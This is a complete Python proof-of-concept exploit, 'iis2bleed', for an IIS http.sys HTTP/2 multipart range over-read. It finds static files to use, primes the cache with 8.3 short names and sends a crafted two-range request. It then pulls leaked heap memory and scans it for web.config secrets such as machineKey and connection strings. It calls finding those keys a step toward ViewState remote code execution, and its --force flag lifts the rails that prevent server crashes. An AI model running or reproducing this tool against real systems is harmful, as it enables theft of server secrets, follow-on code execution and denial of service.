#!/usr/bin/env python3
"""
iis2bleed -- CVE-2026-145705 PoC (http.sys HTTP/2/3 multipart range over-read)

Reads N bytes past the end of an IIS-cached static file over HTTP/2 and dumps
whatever sits behind it in the worker process file-cache heap: web.config,
machineKey, connection strings, buffered page content.

Why it works (short version)
----------------------------
UlPrepareParsedHeaderRangeResponse(), the HTTP/2 + HTTP/3 multipart builder,
snapshots RangeCount *before* UlAdjustRangesToContentSize() drops unsatisfiable
ranges. The adjustment shifts the survivor down and lowers the real count; the
vacated last slot keeps the raw open-ended range. The builder walks one entry
too many.

    Range: bytes=<size>-,<N>-
              ^ starts at EOF -> unsatisfiable -> dropped
                            ^ open-ended -> shifted to slot 0, clamped
                                            slot 1 = stale {N, TO_EOF}

Part 2 therefore starts at file offset N and runs one whole chunk (the file
size) long, so its last N bytes are past the file buffer. http.sys prints the
end offset from the stale length (2^64-1) and it wraps:

    Content-Range: bytes N-(N-2)/size

That line is the success signature. HTTP/1.1 uses UlPrepareCacheMissRangeResponse,
which reads the count *after* adjustment and is not affected.

Safety rails (on by default)
----------------------------
* Refuse a vehicle under 4096 bytes. A response part <= 2 KB takes the kernel
  copy path and can bugcheck 0x3B (SYSTEM_SERVICE_EXCEPTION).
* Cap the over-read distance (N) at 2048 bytes. Applications serving from the
  kernel fragment cache bugcheck 0x12E INVALID_MDL_RANGE.
* Nothing touches a target without an explicit action flag.
* --dry-run prints the plan and sends nothing.

Usage
-----
  python iis2bleed_poc.py -t https://host --probe
  python iis2bleed_poc.py -t https://host --baseline
  python iis2bleed_poc.py -t https://host --shortname
  python iis2bleed_poc.py -t https://host --prime --vehicle /iisstart.png
  python iis2bleed_poc.py -t https://host --leak  --vehicle /iisstart.png
  python iis2bleed_poc.py -t https://host --run
  python iis2bleed_poc.py --selfcheck

Requires: h2  (pip install h2)
"""

import argparse
import os
import re
import socket
import ssl
import sys
import time
import urllib.parse

try:
    import h2.config
    import h2.connection
    import h2.events
    import h2.exceptions
    HAVE_H2 = True
except ImportError:  # reported at runtime, --selfcheck still works
    HAVE_H2 = False

DEFAULT_VEHICLES = [
    "/iisstart.png",
    "/iisstart.htm",
    "/favicon.ico",
    "/logo.png",
    "/assets/logo.png",
    "/images/logo.png",
    "/css/site.css",
    "/js/site.js",
]

MARKERS = [
    b"<configuration",
    b"</configuration>",
    b"<system.web",
    b"<system.webServer",
    b"machineKey",
    b"validationKey=",
    b"decryptionKey=",
    b"connectionString",
    b"<appSettings",
    b"<?xml",
]

MIN_VEHICLE = 4096
MAX_VEHICLE = 256 * 1024
MAX_OOB = 2048
HEX_PREVIEW = 1024


# --------------------------------------------------------------------------
# small helpers
# --------------------------------------------------------------------------

def now():
    return time.strftime("%H:%M:%S")


def log(msg):
    print("[%s] %s" % (now(), msg), flush=True)


def hexdump(data, limit=HEX_PREVIEW):
    if not data:
        return "    (empty)"
    out = []
    shown = data[:limit]
    for off in range(0, len(shown), 16):
        row = shown[off:off + 16]
        hexpart = " ".join("%02x" % b for b in row)
        hexpart = "%-47s" % hexpart
        asciipart = "".join(chr(b) if 32 <= b < 127 else "." for b in row)
        out.append("    %08x  %s  |%s|" % (off, hexpart, asciipart))
    if len(data) > limit:
        out.append("    ... %d more bytes (full copy in the .bin file)"
                   % (len(data) - limit))
    return "\n".join(out)


def printable_ratio(data):
    if not data:
        return 0.0
    good = sum(1 for b in data if 32 <= b < 127 or b in (9, 10, 13))
    return good / float(len(data))


# --------------------------------------------------------------------------
# HTTP/1.1 transport (priming + baseline)
# --------------------------------------------------------------------------

class Resp:
    __slots__ = ("status", "reason", "headers", "body", "raw", "proto")

    def __init__(self, status, reason, headers, body, raw, proto="1.1"):
        self.status = status
        self.reason = reason
        self.headers = headers
        self.body = body
        self.raw = raw
        self.proto = proto

    def header(self, name, default=""):
        return self.headers.get(name.lower(), default)


def _dechunk(body):
    out = bytearray()
    pos = 0
    while True:
        eol = body.find(b"\r\n", pos)
        if eol < 0:
            break
        try:
            size = int(body[pos:eol].split(b";")[0].strip(), 16)
        except ValueError:
            return bytes(body)
        pos = eol + 2
        if size == 0:
            break
        out.extend(body[pos:pos + size])
        pos += size + 2
    return bytes(out)


def _parse_h1(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    status = 0
    reason = ""
    if lines and lines[0]:
        parts = lines[0].split(b" ", 2)
        if len(parts) >= 2:
            try:
                status = int(parts[1])
            except ValueError:
                status = 0
        if len(parts) == 3:
            reason = parts[2].decode("latin-1", "replace")
    headers = {}
    for ln in lines[1:]:
        if b":" in ln:
            k, _, v = ln.partition(b":")
            key = k.strip().lower().decode("latin-1")
            val = v.strip().decode("latin-1")
            if key in headers:
                headers[key] += ", " + val
            else:
                headers[key] = val
    if "chunked" in headers.get("transfer-encoding", "").lower():
        body = _dechunk(body)
    return status, reason, headers, body


class Target:
    def __init__(self, url, port=None, timeout=20.0):
        if "://" not in url:
            url = ("https://" if port == 443 else "http://") + url
        u = urllib.parse.urlsplit(url)
        self.tls = u.scheme.lower() == "https"
        self.host = u.hostname
        if not self.host:
            raise SystemExit("bad target: %s" % url)
        self.port = port or u.port or (443 if self.tls else 80)
        self.timeout = timeout
        default_port = 443 if self.tls else 80
        self.authority = (self.host if self.port == default_port
                          else "%s:%d" % (self.host, self.port))
        self.label = "%s://%s:%d" % ("https" if self.tls else "http",
                                     self.host, self.port)
        self.extra_headers = []

    # ---- HTTP/1.1 -------------------------------------------------------
    def h1(self, path, extra_headers=None, timeout=None):
        timeout = timeout or self.timeout
        try:
            sock = socket.create_connection((self.host, self.port),
                                            timeout=timeout)
            if self.tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sock = ctx.wrap_socket(sock, server_hostname=self.host)
            sock.settimeout(timeout)
            lines = ["GET " + path + " HTTP/1.1",
                     "Host: " + self.authority,
                     "User-Agent: iis2bleed-poc/1.0",
                     "Accept: */*",
                     "Connection: close"]
            for k, v in self.extra_headers:
                lines.append("%s: %s" % (k, v))
            for k, v in (extra_headers or []):
                lines.append("%s: %s" % (k, v))
            sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("latin-1"))
            buf = bytearray()
            try:
                while True:
                    chunk = sock.recv(65536)
                    if not chunk:
                        break
                    buf.extend(chunk)
            except socket.timeout:
                pass
            sock.close()
            status, reason, headers, body = _parse_h1(bytes(buf))
            return Resp(status, reason, headers, body, bytes(buf))
        except OSError as exc:
            return Resp(0, "conn-error: %s" % exc, {}, b"", b"")

    # ---- TLS / ALPN -----------------------------------------------------
    def tls_connect(self, timeout=None):
        if not self.tls:
            raise ValueError("target is not TLS")
        timeout = timeout or self.timeout
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.set_alpn_protocols(["h2", "http/1.1"])
        except NotImplementedError:
            pass
        raw = socket.create_connection((self.host, self.port), timeout=timeout)
        sock = ctx.wrap_socket(raw, server_hostname=self.host)
        sock.settimeout(timeout)
        return sock, sock.selected_alpn_protocol()

    # ---- HTTP/2 ---------------------------------------------------------
    def h2(self, path, extra_headers=None, max_bytes=1024 * 1024,
           timeout=None):
        """One HTTP/2 request. Returns dict with status/headers/body/reset."""
        if not HAVE_H2:
            raise RuntimeError("h2 is not installed: pip install h2")
        timeout = timeout or self.timeout
        sock, alpn = self.tls_connect(timeout)
        if alpn != "h2":
            try:
                sock.close()
            except OSError:
                pass
            return {"alpn": alpn, "status": 0, "headers": {}, "body": b"",
                    "reset": None, "proto": "h1", "truncated": False}

        cfg = h2.config.H2Configuration(client_side=True, header_encoding=None)
        conn = h2.connection.H2Connection(config=cfg)
        conn.initiate_connection()
        sock.sendall(conn.data_to_send())

        sid = conn.get_next_available_stream_id()
        hdrs = [
            (b":method", b"GET"),
            (b":scheme", b"https"),
            (b":authority", self.authority.encode("latin-1")),
            (b":path", path.encode("latin-1")),
            (b"user-agent", b"iis2bleed-poc/1.0"),
            (b"accept", b"*/*"),
        ]
        for k, v in self.extra_headers:
            hdrs.append((k.lower().encode("latin-1"), v.encode("latin-1")))
        for k, v in (extra_headers or []):
            hdrs.append((k.encode("latin-1"), v.encode("latin-1")))
        try:
            conn.send_headers(sid, hdrs, end_stream=True)
            sock.sendall(conn.data_to_send())
        except (h2.exceptions.H2Error, OSError) as exc:
            try:
                sock.close()
            except OSError:
                pass
            return {"alpn": alpn, "status": 0, "headers": {}, "body": b"",
                    "reset": "send-error: %s" % exc, "proto": "h2",
                    "truncated": False}

        headers = {}
        body = bytearray()
        reset = None
        ended = False
        truncated = False
        deadline = time.time() + timeout

        while not ended and time.time() < deadline:
            try:
                data = sock.recv(65536)
            except socket.timeout:
                break
            except OSError as exc:
                reset = "recv-error: %s" % exc
                break
            if not data:
                break
            try:
                events = conn.receive_data(data)
            except h2.exceptions.H2Error as exc:
                reset = "protocol-error: %s" % exc
                break
            for ev in events:
                if isinstance(ev, h2.events.ResponseReceived):
                    for k, v in ev.headers:
                        key = k.decode("latin-1").lower()
                        val = v.decode("latin-1")
                        if key in headers:
                            headers[key] += ", " + val
                        else:
                            headers[key] = val
                elif isinstance(ev, h2.events.DataReceived):
                    body.extend(ev.data)
                    try:
                        conn.acknowledge_received_data(
                            ev.flow_controlled_length, ev.stream_id)
                    except h2.exceptions.H2Error:
                        pass
                    if len(body) > max_bytes:
                        truncated = True
                        try:
                            conn.reset_stream(ev.stream_id,
                                              error_code=0x8)  # CANCEL
                        except h2.exceptions.H2Error:
                            pass
                        ended = True
                        break
                elif isinstance(ev, h2.events.TrailersReceived):
                    for k, v in ev.headers:
                        key = k.decode("latin-1").lower()
                        val = v.decode("latin-1")
                        headers.setdefault(key, val)
                elif isinstance(ev, h2.events.StreamEnded):
                    ended = True
                elif isinstance(ev, h2.events.StreamReset):
                    reset = "RST_STREAM 0x%x" % ev.error_code
                    ended = True
            pending = conn.data_to_send()
            if pending:
                try:
                    sock.sendall(pending)
                except OSError:
                    break
        try:
            sock.close()
        except OSError:
            pass

        status = 0
        try:
            status = int(headers.get(":status", "0"))
        except ValueError:
            status = 0
        return {"alpn": alpn, "status": status, "headers": headers,
                "body": bytes(body), "reset": reset, "proto": "h2",
                "truncated": truncated}


# --------------------------------------------------------------------------
# multipart parsing + leak extraction
# --------------------------------------------------------------------------

def split_multipart(body, boundary):
    """Split a multipart/byteranges body into (headers, data) pairs."""
    delim = b"--" + boundary
    parts = []
    pos = body.find(delim)
    while pos != -1:
        cur = pos + len(delim)
        if body[cur:cur + 2] == b"--":
            break
        if body[cur:cur + 2] == b"\r\n":
            cur += 2
        nxt = body.find(b"\r\n" + delim, cur)
        if nxt == -1:
            chunk = body[cur:]
            pos = -1
        else:
            chunk = body[cur:nxt]
            pos = nxt + 2
        head, sep, data = chunk.partition(b"\r\n\r\n")
        headers = {}
        for ln in head.split(b"\r\n"):
            if b":" in ln:
                k, _, v = ln.partition(b":")
                headers[k.strip().lower().decode("latin-1")] = (
                    v.strip().decode("latin-1"))
        parts.append((headers, data))
    return parts


def parse_content_range(value):
    m = re.search(r"bytes\s+(\d+)-(\d+)/(\d+|\*)", value or "")
    if not m:
        return None
    return int(m.group(1)), int(m.group(2)), m.group(3)


def analyse_response(res, expected_size=None):
    """Look at a 206 for the stale-slot signature and pull the over-read."""
    info = {
        "signature": False,
        "parts": [],
        "oob": b"",
        "oob_start": 0,
        "size": 0,
        "boundary": None,
        "note": "",
    }
    ctype = res.get("headers", {}).get("content-type", "")
    info["ctype"] = ctype
    m = re.search(r'boundary="?([^";,]+)"?', ctype, re.I)
    if not m:
        info["note"] = "no multipart boundary in Content-Type"
        return info
    boundary = m.group(1).strip().encode("latin-1")
    info["boundary"] = boundary.decode("latin-1")

    parts = split_multipart(res["body"], boundary)
    if not parts:
        info["note"] = "multipart boundary not found in body"
        return info

    for headers, data in parts:
        cr = headers.get("content-range", "")
        parsed = parse_content_range(cr)
        entry = {
            "content_range": cr,
            "length": len(data),
            "start": None,
            "end": None,
            "size": None,
        }
        if parsed:
            entry["start"], entry["end"], size_s = parsed
            if size_s != "*":
                entry["size"] = int(size_s)
        info["parts"].append(entry)

        if parsed and entry["end"] is not None and entry["end"] < entry["start"]:
            # the wrap signature: end == start - 2
            info["signature"] = True
            info["oob_start"] = entry["start"]
            size = entry["size"] or expected_size or entry["start"]
            info["size"] = size
            cut = max(0, size - entry["start"])
            info["oob"] = data[cut:]
            info["expected_oob"] = entry["start"]
            info["part_expected_len"] = size
            info["part_received_len"] = len(data)
    if not info["signature"]:
        info["note"] = "no Content-Range with end < start"
    return info


def scan_markers(data):
    hits = []
    for marker in MARKERS:
        pos = data.find(marker)
        if pos >= 0:
            hits.append((marker.decode("latin-1"), pos))
    return hits


# --------------------------------------------------------------------------
# actions
# --------------------------------------------------------------------------

def action_probe(t):
    log("target %s" % t.label)
    r = t.h1("/")
    log("HTTP/1.1 GET /            -> %d %s" % (r.status, r.reason))
    log("  server                  -> %s" % r.header("server", "absent"))
    log("  x-aspnet-version        -> %s"
        % r.header("x-aspnet-version", "absent"))
    log("  accept-ranges           -> %s" % r.header("accept-ranges", "absent"))

    if t.tls:
        if not HAVE_H2:
            log("h2 library missing; cannot probe ALPN (pip install h2)")
            return {"h2": False}
        try:
            sock, alpn = t.tls_connect()
            sock.close()
        except OSError as exc:
            log("TLS handshake failed: %s" % exc)
            return {"h2": False}
        log("ALPN negotiated          -> %s" % (alpn or "none (HTTP/1.1)"))
        if alpn != "h2":
            log("VERDICT: no HTTP/2 on this endpoint -> CVE not reachable here")
            return {"h2": False}
        res = t.h2("/", max_bytes=65536)
        log("HTTP/2 GET /             -> %d (reset=%s)"
            % (res["status"], res["reset"]))
        if res["status"] in (401, 403):
            log("VERDICT: HTTP/2 negotiated, but auth blocks anonymous")
            log("priming (status %d). The trigger needs an anonymous static"
                % res["status"])
            log("file; supply credentials with -H or use an open path.")
            return {"h2": True, "auth": True}
        log("VERDICT: HTTP/2 negotiated, endpoint is in scope for the trigger")
        return {"h2": True}
    else:
        log("cleartext endpoint: IIS serves HTTP/2 only over TLS, so the")
        log("trigger cannot be delivered to this listener. Checking :443 ...")
        if HAVE_H2:
            alt = Target("https://%s:443" % t.host, timeout=5.0)
            try:
                sock, alpn = alt.tls_connect(timeout=5.0)
                sock.close()
                if alpn == "h2":
                    log("  %s -> TLS ok, ALPN h2 (use this URL instead)"
                        % alt.label)
                    return {"h2": True, "alt": alt}
                log("  %s -> TLS ok, ALPN %s" % (alt.label, alpn or "none"))
            except OSError as exc:
                log("  %s -> %s" % (alt.label, exc))
        return {"h2": False}


def crawl_static_paths(t):
    found = []
    r = t.h1("/")
    if r.status == 200 and r.body:
        text = r.body.decode("latin-1", "replace")
        for m in re.finditer(
                r'(?:src|href)\s*=\s*["\'](/[^"\'?#]+\.(?:png|jpe?g|gif|ico|css|js|svg|woff2?))["\']',
                text, re.I):
            path = m.group(1)
            if path not in found:
                found.append(path)
    return found[:10]


def action_baseline(t, candidates, per_request_timeout=None):
    log("looking for a public static vehicle (4 KB .. 256 KB, ranges on)")
    paths = list(candidates)
    for extra in crawl_static_paths(t):
        if extra not in paths:
            paths.append(extra)

    good = []
    seen = set()
    for path in paths:
        if path in seen:
            continue
        seen.add(path)
        r = t.h1(path, timeout=per_request_timeout)
        if r.status != 200:
            log("  %-32s -> %d" % (path, r.status))
            continue
        try:
            size = int(r.header("content-length", "0"))
        except ValueError:
            size = len(r.body)
        ranges = r.header("accept-ranges", "")
        ok = (MIN_VEHICLE <= size <= MAX_VEHICLE
              and "bytes" in ranges.lower())
        log("  %-32s -> 200 size=%-7d accept-ranges=%s %s"
            % (path, size, ranges or "absent", "OK" if ok else "skip"))
        if ok:
            good.append({"path": path, "size": size})

    if not good:
        log("no usable vehicle. Need a public static file between 4 KB and")
        log("256 KB that answers with Accept-Ranges: bytes.")
        return []
    log("vehicle candidates: %s"
        % ", ".join("%s(%d)" % (g["path"], g["size"]) for g in good))
    return good


def action_shortname(t, names, quiet=False):
    results = []
    for name in names:
        path = name if name.startswith("/") else "/" + name
        codes = []
        last = None
        for _ in range(2):
            r = t.h1(path)
            codes.append(r.status)
            last = r
            time.sleep(0.08)
        body = (last.body if last else b"")
        substatus = ""
        m = re.search(rb"HTTP Error (404\.\d+)", body)
        if m:
            substatus = m.group(1).decode("latin-1")
        blocked = substatus == "404.5"
        results.append({"name": name, "codes": codes,
                        "substatus": substatus, "blocked": blocked})
        if not quiet:
            note = ""
            if blocked:
                note = "blocked by the '~' rule -> short name will not cache"
            elif codes and codes[-1] == 404:
                note = "404 after two hits: cache-then-reject looks right"
            log("  %-16s -> %s %s%s"
                % (path, codes, substatus, ("  " + note) if note else ""))
    return results


def action_prime(t, vehicle, shortnames, quiet=False):
    if not quiet:
        log("priming: 2x vehicle, 2x short name")
    r = None
    for i in range(2):
        r = t.h1(vehicle)
        if not quiet:
            log("  vehicle  %-28s -> %d (%d bytes)"
                % (vehicle, r.status, len(r.body)))
        time.sleep(0.05)
    sn = action_shortname(t, shortnames, quiet=quiet)
    return sn


def action_leak(t, vehicle, oob, save_dir=".", quiet=False,
                allow_unsafe=False):
    if not t.tls:
        log("refusing: the trigger needs HTTP/2, and IIS does not serve it")
        log("over cleartext. Point -t at the https:// listener.")
        return None
    if oob > MAX_OOB and not allow_unsafe:
        log("refusing N=%d: cap is %d bytes to avoid walking into"
            % (oob, MAX_OOB))
        log("uncommitted memory. Use --force to override.")
        return None

    r = t.h1(vehicle)
    try:
        size = int(r.header("content-length", "0")) or len(r.body)
    except ValueError:
        size = len(r.body)
    if size < MIN_VEHICLE and not allow_unsafe:
        log("refusing: vehicle is %d bytes, below the %d byte floor"
            % (size, MIN_VEHICLE))
        log("(parts <= 2 KB can bugcheck 0x3B). Use --force to override.")
        return None
    if oob >= size:
        log("refusing: N=%d must stay below the file size (%d)" % (oob, size))
        return None

    range_value = "bytes=%d-,%d-" % (size, oob)
    if not quiet:
        log("HTTP/2 %s" % vehicle)
        log("  Range: %s   (N=%d, size=%d)" % (range_value, oob, size))

    res = t.h2(vehicle, extra_headers=[("range", range_value)])
    info = analyse_response(res, expected_size=size)

    if not quiet:
        log("  status=%d reset=%s body=%d bytes"
            % (res["status"], res["reset"], len(res["body"])))
        if info.get("ctype"):
            log("  content-type=%s" % info["ctype"])
        for i, p in enumerate(info["parts"], 1):
            log("  part %d: %-34s length=%d"
                % (i, p["content_range"] or "(no Content-Range)", p["length"]))
        if info["signature"]:
            log("  >>> SIGNATURE: Content-Range end < start")
            log("  >>> over-read bytes: %d (part starts at %d, file size %d)"
                % (len(info["oob"]), info["oob_start"], info["size"]))
            hits = scan_markers(info["oob"])
            if hits:
                for name, pos in hits:
                    log("  >>> marker %-16s at +0x%x" % (name, pos))
            else:
                log("  >>> no web.config markers in this slice"
                    " (printable %.1f%%)" % (100.0 * printable_ratio(info["oob"])))
            print(hexdump(info["oob"]))
        elif info["note"]:
            log("  %s" % info["note"])

    if save_dir and res["body"]:
        os.makedirs(save_dir, exist_ok=True)
        base = os.path.join(save_dir, "leak_%s_%d_%d"
                            % (re.sub(r"[^0-9A-Za-z_.-]", "_", t.host),
                               t.port, oob))
        try:
            with open(base + ".bin", "wb") as fh:
                fh.write(info["oob"] if info["signature"] else res["body"])
            with open(base + ".http2", "wb") as fh:
                fh.write(res["body"])
        except OSError as exc:
            log("could not save response: %s" % exc)

    return {"size": size, "res": res, "info": info, "range": range_value}


def action_run(t, args):
    print("=" * 78)
    log("iis2bleed run against %s" % t.label)
    print("=" * 78)

    probe = action_probe(t)
    if probe.get("alt"):
        t = probe["alt"]
        log("switching to %s" % t.label)
    if not probe.get("h2"):
        log("stopping: HTTP/2 is not available on this endpoint.")
        log("An HTTP/1.1-only listener cannot reach CVE-2026-145705.")
        return 2

    vehicles = ([{"path": v if v.startswith("/") else "/" + v, "size": 0}
                 for v in args.vehicle] if args.vehicle
                else action_baseline(t, DEFAULT_VEHICLES))
    if not vehicles:
        return 3

    names = [n.strip() for n in args.shortnames.split(",") if n.strip()]
    print()
    log("8.3 short-name check")
    sn = action_shortname(t, names)
    if all(s["blocked"] for s in sn):
        log("all short names blocked by the '~' rule; web.config cannot be")
        log("cached this way on this host.")

    sweep = [int(x) for x in args.oob_sweep.split(",") if x.strip()]
    sweep = [n for n in sweep if 0 < n <= (MAX_OOB if not args.force else 65535)]

    aggregate = bytearray()
    found = False
    print()
    for attempt in range(1, args.attempts + 1):
        log("attempt %d/%d" % (attempt, args.attempts))
        for v in vehicles:
            path = v["path"]
            action_prime(t, path, names)
            for n in sweep:
                out = action_leak(t, path, n, save_dir=args.out,
                                  quiet=False, allow_unsafe=args.force)
                if not out:
                    continue
                info = out["info"]
                if info["signature"]:
                    chunk = info["oob"]
                    if chunk and chunk not in aggregate:
                        aggregate.extend(b"\n<!-- %s N=%d -->\n" % (
                            path.encode(), n))
                        aggregate.extend(chunk)
                    found = True
                time.sleep(0.05)

    print()
    print("=" * 78)
    if found:
        log("VERDICT: VULNERABLE -- stale-slot over-read confirmed")
        log("aggregate over-read: %d bytes" % len(aggregate))
        hits = scan_markers(aggregate)
        if hits:
            for name, pos in hits:
                log("  marker %-16s at +0x%x" % (name, pos))
            if (b"machineKey" in aggregate
                    or b"validationKey=" in aggregate
                    or b"decryptionKey=" in aggregate):
                log("  machineKey material present -> ViewState RCE stage")
        else:
            log("  no web.config markers in the collected slices; try more")
            log("  attempts, other vehicles, or a larger --oob-sweep.")
        if aggregate and args.out:
            os.makedirs(args.out, exist_ok=True)
            path = os.path.join(args.out, "aggregate_%s_%d.bin"
                                % (re.sub(r"[^0-9A-Za-z_.-]", "_", t.host),
                                   t.port))
            with open(path, "wb") as fh:
                fh.write(aggregate)
            log("aggregate written to %s" % path)
        print(hexdump(bytes(aggregate), limit=2048))
        return 0
    log("VERDICT: no stale-slot signature observed")
    log("Either the host is patched, the cache layout did not place")
    log("web.config behind the vehicle, or the 8.3 name did not cache.")
    return 4


# --------------------------------------------------------------------------
# offline self-check
# --------------------------------------------------------------------------

def selfcheck():
    boundary = "0f5c2c8e9b1a4d7e"
    size = 8192
    n = 1024
    tail = bytes((i % 251) for i in range(size - n))
    oob = b"\x00" * 64 + b"<configuration><system.web><machineKey validationKey=\"DEADBEEF\" />" \
        b"<connectionStrings><add connectionString=\"Server=db01;Password=hunter2\" />" \
        b"</connectionStrings></system.web></configuration>"
    oob = oob.ljust(n, b"\x00")[:n]

    def part(cr, payload):
        return (b"--" + boundary.encode() + b"\r\n"
                b"Content-Type: application/octet-stream\r\n"
                b"Content-Range: " + cr.encode() + b"\r\n\r\n"
                + payload + b"\r\n")

    body = (part("bytes %d-%d/%d" % (n, size - 1, size), tail)
            + part("bytes %d-%d/%d" % (n, n - 2, size), tail + oob)
            + b"--" + boundary.encode() + b"--\r\n")

    res = {"headers": {"content-type":
                       "multipart/byteranges; boundary=%s" % boundary},
           "body": body}
    info = analyse_response(res)

    ok = True
    if not info["signature"]:
        print("FAIL: signature not detected")
        ok = False
    if info["oob"] != oob:
        print("FAIL: over-read slice mismatch (%d vs %d bytes)"
              % (len(info["oob"]), len(oob)))
        ok = False
    hits = scan_markers(info["oob"])
    names = [h[0] for h in hits]
    for want in ("<configuration", "machineKey", "validationKey=",
                 "connectionString"):
        if want not in names:
            print("FAIL: marker %s not found (got %s)" % (want, names))
            ok = False
    if ok:
        print("[selfcheck] multipart parser   : OK")
        print("[selfcheck] signature wrap     : OK (end == start - 2)")
        print("[selfcheck] over-read slice    : OK (%d bytes)" % len(info["oob"]))
        print("[selfcheck] marker scan        : OK %s" % names)
        print("[selfcheck] hexdump preview    :")
        print(hexdump(info["oob"], limit=256))
    return 0 if ok else 1


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def build_parser():
    ap = argparse.ArgumentParser(
        description="iis2bleed (CVE-2026-145705) PoC -- http.sys HTTP/2 "
                    "multipart range over-read")
    ap.add_argument("-t", "--target",
                    help="target URL or host[:port]")
    ap.add_argument("-p", "--port", type=int, default=None)
    ap.add_argument("--probe", action="store_true",
                    help="HTTP version / ALPN / server header check")
    ap.add_argument("--baseline", action="store_true",
                    help="discover usable public static vehicles")
    ap.add_argument("--shortname", action="store_true",
                    help="test 8.3 short names")
    ap.add_argument("--prime", action="store_true",
                    help="2x vehicle + 2x short name")
    ap.add_argument("--leak", action="store_true",
                    help="send the two-range HTTP/2 request")
    ap.add_argument("--run", action="store_true",
                    help="probe / baseline / shortname / prime / sweep")
    ap.add_argument("--vehicle", action="append", default=[],
                    help="public static file to use (repeatable or comma list)")
    ap.add_argument("--shortnames", default="WEB~1.CON,WEB~2.CON",
                    help="comma list of 8.3 names to test")
    ap.add_argument("--oob", type=int, default=1024,
                    help="over-read distance for --leak (default 1024)")
    ap.add_argument("--oob-sweep", default="256,512,1024,1536,2048",
                    help="N values used by --run")
    ap.add_argument("--attempts", type=int, default=2,
                    help="prime+leak rounds for --run (default 2)")
    ap.add_argument("--force", action="store_true",
                    help="lift the 4 KB vehicle and 2 KB N rails")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the plan, send nothing")
    ap.add_argument("--selfcheck", action="store_true",
                    help="offline parser/signature test")
    ap.add_argument("--out", default=".",
                    help="directory for captured bytes (default .)")
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument("-v", "--verbose", action="store_true")
    ap.add_argument("-H", "--header", action="append", default=[],
                    help="extra header 'Name: value' (repeatable), e.g. a "
                         "cookie or bearer token")
    return ap


def main(argv=None):
    args = build_parser().parse_args(argv)
    if args.selfcheck:
        return selfcheck()
    if not args.target:
        print("need -t/--target (or --selfcheck)")
        return 2

    vehicles = []
    for item in args.vehicle:
        vehicles.extend(x.strip() for x in item.split(",") if x.strip())
    args.vehicle = vehicles

    try:
        t = Target(args.target, args.port, args.timeout)
    except SystemExit as exc:
        print(exc)
        return 2

    for raw_header in args.header:
        name, _, value = raw_header.partition(":")
        if name.strip() and value.strip():
            t.extra_headers.append((name.strip(), value.strip()))

    if not HAVE_H2 and (args.leak or args.run or args.probe):
        print("h2 is required for HTTP/2 actions: pip install h2")
        if not (args.prime or args.shortname or args.baseline):
            return 2

    if args.dry_run:
        print("dry run against %s" % t.label)
        print("  probe        : HTTP/1.1 GET /  + ALPN h2 check")
        if args.vehicle or args.run:
            for v in (args.vehicle or ["<auto-discovered>"]):
                print("  baseline     : GET %s" % v)
                print("  prime        : GET %s x2" % v)
                print("  shortnames   : GET %s x2"
                      % ", ".join(args.shortnames.split(",")))
                for n in [int(x) for x in args.oob_sweep.split(",") if x.strip()]:
                    print("  leak         : HTTP/2 GET %s  Range: bytes=<size>-,%d-"
                          % (v, n))
        print("nothing was sent.")
        return 0

    if args.run:
        return action_run(t, args)

    rc = 0
    acted = False

    if args.probe:
        acted = True
        action_probe(t)
        print()

    vehicle_paths = []
    if args.baseline or args.run or args.prime or args.leak:
        if args.vehicle:
            for v in args.vehicle:
                if not v.startswith("/"):
                    v = "/" + v
                vehicle_paths.append({"path": v, "size": 0})
        else:
            vehicle_paths = action_baseline(t, DEFAULT_VEHICLES)
            if not vehicle_paths:
                return 3
            vehicle_paths = vehicle_paths[:1]
        print()

    names = [n.strip() for n in args.shortnames.split(",") if n.strip()]

    if args.baseline:
        acted = True

    if args.shortname:
        acted = True
        log("8.3 short-name check on %s" % t.label)
        action_shortname(t, names)
        print()

    if args.prime:
        acted = True
        for v in vehicle_paths:
            action_prime(t, v["path"], names)
        print()

    if args.leak:
        acted = True
        for v in vehicle_paths:
            action_leak(t, v["path"], args.oob, save_dir=args.out,
                        allow_unsafe=args.force)
            print()

    if not acted:
        build_parser().print_help()
        return 2
    return rc


if __name__ == "__main__":
    sys.exit(main())
